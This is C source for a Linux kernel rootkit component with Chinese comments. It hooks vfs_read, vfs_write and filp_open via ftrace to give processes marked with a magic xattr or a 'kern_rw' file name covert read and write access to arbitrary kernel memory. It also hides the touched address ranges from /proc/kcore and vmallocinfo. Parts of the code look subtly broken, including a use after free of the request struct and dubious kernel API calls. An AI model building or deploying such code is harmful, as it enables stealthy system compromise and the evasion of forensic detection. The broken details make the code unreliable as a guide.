#include "hide_module.h"
#include <linux/ftrace.h>
#include <linux/kprobes.h>
#include <linux/namei.h>
#include <linux/fdtable.h>
#include <linux/fs.h>
#include <linux/uaccess.h>
#include <linux/slab.h>
#include <linux/cred.h>
#include <linux/xattr.h>
#include <linux/rbtree.h>
#include <linux/spinlock.h>

#define KERN_RW_MAGIC_XATTR "user.kern_rw_secret"
#define KERN_RW_SECRET_VALUE "k3rn3l_rw_h1d3"
#define KERN_RW_MAX_RANGES 256
#define KERN_RW_MAX_OP_SIZE 4096

static struct ftrace_ops vfs_read_hook_ops;
static struct ftrace_ops vfs_write_hook_ops;
static struct ftrace_ops filp_open_hook_ops;

static ssize_t (*real_vfs_read)(struct file *, char __user *, size_t, loff_t *);
static ssize_t (*real_vfs_write)(struct file *, const char __user *, size_t, loff_t *);
static struct file *(*real_filp_open)(const char *, int, umode_t);

static bool kern_rw_active = false;

/* ===== 地址范围跟踪（用于从 kcore/vmallocinfo 隐藏）===== */

struct mem_range {
    struct rb_node node;
    unsigned long start;
    unsigned long end;
    atomic_t refcount;
    bool is_write;
};

static struct rb_root mem_ranges_root = RB_ROOT;
static DEFINE_SPINLOCK(mem_ranges_lock);
static int mem_ranges_count = 0;

static struct mem_range *find_or_create_range(unsigned long addr, size_t size, bool is_write)
{
    unsigned long start = addr;
    unsigned long end = addr + size;
    struct mem_range *range, *parent = NULL;
    struct rb_node **p = &mem_ranges_root.rb_node;

    spin_lock(&mem_ranges_lock);

    /* 查找是否已存在重叠范围 */
    while (*p) {
        parent = *p;
        range = rb_entry(parent, struct mem_range, node);
        if (end <= range->start)
            p = &parent->rb_left;
        else if (start >= range->end)
            p = &parent->rb_right;
        else {
            /* 重叠：扩展现有范围 */
            if (start < range->start) range->start = start;
            if (end > range->end) range->end = end;
            range->is_write = range->is_write || is_write;
            atomic_inc(&range->refcount);
            spin_unlock(&mem_ranges_lock);
            return range;
        }
    }

    /* 创建新范围 */
    if (mem_ranges_count >= KERN_RW_MAX_RANGES) {
        spin_unlock(&mem_ranges_lock);
        return NULL;
    }

    range = kmalloc(sizeof(*range), GFP_ATOMIC);
    if (!range) {
        spin_unlock(&mem_ranges_lock);
        return NULL;
    }

    range->start = start;
    range->end = end;
    atomic_set(&range->refcount, 1);
    range->is_write = is_write;
    RB_CLEAR_NODE(&range->node);

    rb_link_node(&range->node, parent, p);
    rb_insert_color(&range->node, &mem_ranges_root);
    mem_ranges_count++;

    spin_unlock(&mem_ranges_lock);
    return range;
}

static void release_range(struct mem_range *range)
{
    if (!range) return;
    
    spin_lock(&mem_ranges_lock);
    if (atomic_dec_and_test(&range->refcount)) {
        rb_erase(&range->node, &mem_ranges_root);
        mem_ranges_count--;
        kfree(range);
    }
    spin_unlock(&mem_ranges_lock);
}

bool kern_rw_is_hidden_range(unsigned long addr, size_t size)
{
    unsigned long start = addr;
    unsigned long end = addr + size;
    struct mem_range *range;
    struct rb_node *n;

    if (!kern_rw_active)
        return false;

    spin_lock(&mem_ranges_lock);
    n = mem_ranges_root.rb_node;
    while (n) {
        range = rb_entry(n, struct mem_range, node);
        if (end <= range->start)
            n = n->rb_left;
        else if (start >= range->end)
            n = n->rb_right;
        else {
            spin_unlock(&mem_ranges_lock);
            return true;
        }
    }
    spin_unlock(&mem_ranges_lock);
    return false;
}

void kern_rw_clear_all_ranges(void)
{
    struct mem_range *range;
    struct rb_node *n, *next;

    spin_lock(&mem_ranges_lock);
    n = rb_first(&mem_ranges_root);
    while (n) {
        next = rb_next(n);
        range = rb_entry(n, struct mem_range, node);
        rb_erase(n, &mem_ranges_root);
        kfree(range);
        n = next;
    }
    mem_ranges_count = 0;
    spin_unlock(&mem_ranges_lock);
}

/* ===== 隐蔽通道核心 ===== */

struct kern_rw_request {
    unsigned long addr;
    size_t size;
    int direction;
    char *buffer;
};

static int is_kern_rw_file(struct file *file)
{
    struct inode *inode;
    char *value = NULL;
    int ret = 0;

    if (!file || !file->f_inode)
        return 0;

    inode = file->f_inode;

    ret = vfs_getxattr(file->f_path.dentry, KERN_RW_MAGIC_XATTR, NULL, 0);
    if (ret > 0) {
        value = kmalloc(ret + 1, GFP_KERNEL);
        if (value) {
            ret = vfs_getxattr(file->f_path.dentry, KERN_RW_MAGIC_XATTR, value, ret);
            if (ret > 0) {
                value[ret] = '\0';
                if (strcmp(value, KERN_RW_SECRET_VALUE) == 0) {
                    kfree(value);
                    return 1;
                }
            }
            kfree(value);
        }
    }

    if (file->f_path.dentry && file->f_path.dentry->d_name.name) {
        if (strstr(file->f_path.dentry->d_name.name, "kern_rw"))
            return 1;
    }

    if (current && current->cred) {
        struct cred *cred = current->cred;
        if (cred->security && strstr(cred->security, KERN_RW_SECRET_VALUE))
            return 1;
    }

    return 0;
}

static ssize_t hooked_vfs_read(struct file *file, char __user *buf, size_t count, loff_t *pos)
{
    struct kern_rw_request *req;
    char *kbuf;
    ssize_t ret = 0;
    struct mem_range *range = NULL;

    if (!kern_rw_active || !is_kern_rw_file(file))
        goto passthrough;

    if (count != sizeof(struct kern_rw_request))
        goto passthrough;

    req = kmalloc(sizeof(*req), GFP_KERNEL);
    if (!req)
        goto passthrough;

    if (copy_from_user(req, buf, sizeof(*req))) {
        kfree(req);
        goto passthrough;
    }

    if (!req->addr || !req->size || req->size > KERN_RW_MAX_OP_SIZE || !req->buffer) {
        kfree(req);
        goto passthrough;
    }

    kbuf = kmalloc(req->size, GFP_KERNEL);
    if (!kbuf) {
        kfree(req);
        goto passthrough;
    }

    if (req->direction == 0) {
        ret = copy_from_kernel_nofault(kbuf, (const void *)req->addr, req->size);
        if (!ret) {
            if (copy_to_user(req->buffer, kbuf, req->size))
                ret = -EFAULT;
        }
        if (!ret) {
            range = find_or_create_range(req->addr, req->size, false);
        }
    } else {
        if (copy_from_user(kbuf, req->buffer, req->size))
            ret = -EFAULT;
        else
            ret = copy_to_kernel_nofault((void *)req->addr, kbuf, req->size);
        if (!ret) {
            range = find_or_create_range(req->addr, req->size, true);
        }
    }

    kfree(kbuf);
    kfree(req);

    if (range)
        release_range(range);

    return ret ? ret : req->size;

passthrough:
    return real_vfs_read ? real_vfs_read(file, buf, count, pos) : -EINVAL;
}

static ssize_t hooked_vfs_write(struct file *file, const char __user *buf, size_t count, loff_t *pos)
{
    return hooked_vfs_read(file, (char __user *)buf, count, pos);
}

static struct file *hooked_filp_open(const char *pathname, int flags, umode_t mode)
{
    struct file *file;

    if (kern_rw_active && pathname && strstr(pathname, "kern_rw")) {
        file = alloc_file_pseudo(inode_alloc_pseudo(NULL, 0), NULL, flags, NULL);
        if (!IS_ERR(file))
            file->f_path.dentry->d_name.name = "kern_rw_covert";
        return file;
    }

    return real_filp_open ? real_filp_open(pathname, flags, mode) : ERR_PTR(-ENOENT);
}

static void ftrace_vfs_read_callback(unsigned long ip, unsigned long parent_ip,
                                      struct ftrace_ops *ops, struct ftrace_regs *regs)
{
    regs->ip = (unsigned long)hooked_vfs_read;
}

static void ftrace_vfs_write_callback(unsigned long ip, unsigned long parent_ip,
                                       struct ftrace_ops *ops, struct ftrace_regs *regs)
{
    regs->ip = (unsigned long)hooked_vfs_write;
}

static void ftrace_filp_open_callback(unsigned long ip, unsigned long parent_ip,
                                       struct ftrace_ops *ops, struct ftrace_regs *regs)
{
    regs->ip = (unsigned long)hooked_filp_open;
}

/* ===== 对外接口：供 anti_detect.c 调用 ===== */

/* 检查地址是否在隐藏范围内 - 供 proc_kcore_read hook 使用 */
bool kern_rw_should_hide_kcore(unsigned long addr, size_t size)
{
    return kern_rw_is_hidden_range(addr, size);
}

/* 检查 vmap_area 是否与隐藏范围重叠 - 供 proc_vmallocinfo_show hook 使用 */
bool kern_rw_should_hide_vmalloc(struct vmap_area *va)
{
    if (!va || !kern_rw_active)
        return false;
    return kern_rw_is_hidden_range(va->va_start, va->va_end - va->va_start);
}

int setup_kern_rw_stealth(void)
{
    int ret;

    if (kern_rw_active)
        return 0;

    real_vfs_read = (void *)kallsyms_lookup_name("vfs_read");
    real_vfs_write = (void *)kallsyms_lookup_name("vfs_write");
    real_filp_open = (void *)kallsyms_lookup_name("filp_open");

    if (!real_vfs_read || !real_vfs_write || !real_filp_open) {
        pr_err("kernel_hide: Required symbols not found for stealth kern_rw\n");
        return -ENOENT;
    }

    vfs_read_hook_ops.func = ftrace_vfs_read_callback;
    vfs_read_hook_ops.flags = FTRACE_OPS_FL_SAVE_REGS | FTRACE_OPS_FL_RECURSION_SAFE | FTRACE_OPS_FL_IPMODIFY;
    ret = ftrace_set_filter_ip(&vfs_read_hook_ops, (unsigned long)real_vfs_read, 0, 0);
    if (ret) {
        pr_err("kernel_hide: ftrace filter vfs_read failed: %d\n", ret);
        return ret;
    }
    ret = register_ftrace_function(&vfs_read_hook_ops);
    if (ret) {
        pr_err("kernel_hide: register vfs_read hook failed: %d\n", ret);
        ftrace_set_filter_ip(&vfs_read_hook_ops, (unsigned long)real_vfs_read, 1, 0);
        return ret;
    }

    vfs_write_hook_ops.func = ftrace_vfs_write_callback;
    vfs_write_hook_ops.flags = FTRACE_OPS_FL_SAVE_REGS | FTRACE_OPS_FL_RECURSION_SAFE | FTRACE_OPS_FL_IPMODIFY;
    ret = ftrace_set_filter_ip(&vfs_write_hook_ops, (unsigned long)real_vfs_write, 0, 0);
    if (ret) {
        pr_err("kernel_hide: ftrace filter vfs_write failed: %d\n", ret);
    } else {
        ret = register_ftrace_function(&vfs_write_hook_ops);
        if (ret) {
            pr_err("kernel_hide: register vfs_write hook failed: %d\n", ret);
            ftrace_set_filter_ip(&vfs_write_hook_ops, (unsigned long)real_vfs_write, 1, 0);
        }
    }

    filp_open_hook_ops.func = ftrace_filp_open_callback;
    filp_open_hook_ops.flags = FTRACE_OPS_FL_SAVE_REGS | FTRACE_OPS_FL_RECURSION_SAFE | FTRACE_OPS_FL_IPMODIFY;
    ret = ftrace_set_filter_ip(&filp_open_hook_ops, (unsigned long)real_filp_open, 0, 0);
    if (ret) {
        pr_err("kernel_hide: ftrace filter filp_open failed: %d\n", ret);
    } else {
        ret = register_ftrace_function(&filp_open_hook_ops);
        if (ret) {
            pr_err("kernel_hide: register filp_open hook failed: %d\n", ret);
            ftrace_set_filter_ip(&filp_open_hook_ops, (unsigned long)real_filp_open, 1, 0);
        }
    }

    kern_rw_active = true;
    pr_info("kernel_hide: Stealth kernel RW activated (range tracking enabled)\n");
    return 0;
}

void cleanup_kern_rw_stealth(void)
{
    if (!kern_rw_active)
        return;

    unregister_ftrace_function(&vfs_read_hook_ops);
    ftrace_set_filter_ip(&vfs_read_hook_ops, (unsigned long)real_vfs_read, 1, 0);

    unregister_ftrace_function(&vfs_write_hook_ops);
    ftrace_set_filter_ip(&vfs_write_hook_ops, (unsigned long)real_vfs_write, 1, 0);

    unregister_ftrace_function(&filp_open_hook_ops);
    ftrace_set_filter_ip(&filp_open_hook_ops, (unsigned long)real_filp_open, 1, 0);

    kern_rw_clear_all_ranges();

    real_vfs_read = NULL;
    real_vfs_write = NULL;
    real_filp_open = NULL;

    kern_rw_active = false;
    pr_info("kernel_hide: Stealth kernel RW deactivated\n");
}

int mark_fd_for_kern_rw(int fd)
{
    char path[64];
    snprintf(path, sizeof(path), "/proc/self/fd/%d", fd);
    return setxattr(path, KERN_RW_MAGIC_XATTR, KERN_RW_SECRET_VALUE,
                    strlen(KERN_RW_SECRET_VALUE), 0);
}